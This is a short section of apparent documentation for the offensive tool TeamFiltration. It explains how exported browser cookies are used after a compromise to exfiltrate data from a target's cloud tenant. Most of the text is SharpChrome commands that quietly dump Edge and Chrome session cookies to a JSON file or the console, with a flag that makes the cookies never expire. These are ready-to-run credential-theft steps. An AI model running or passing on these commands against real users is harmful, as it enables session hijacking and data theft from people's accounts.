## Cookies
Post-Compromise, TeamFiltration can parse and utilize exported cookies in order to exfiltrate data from a targets tenant. Example using SharpChrome. 

```

Dumping Edge cookies on disk:
.\SharpChrome.exe cookies /browser:edge /format:json /setneverexpire  /quiet /consoleoutfile:cookieDump.json

Dumping Chrome cookies on disk(Defualt):
.\SharpChrome.exe cookies /format:json /setneverexpire  /quiet /consoleoutfile:cookieDump.json

Dumping Chrome cookies stdout

.\SharpChrome.exe cookies /format:json /setneverexpire
```

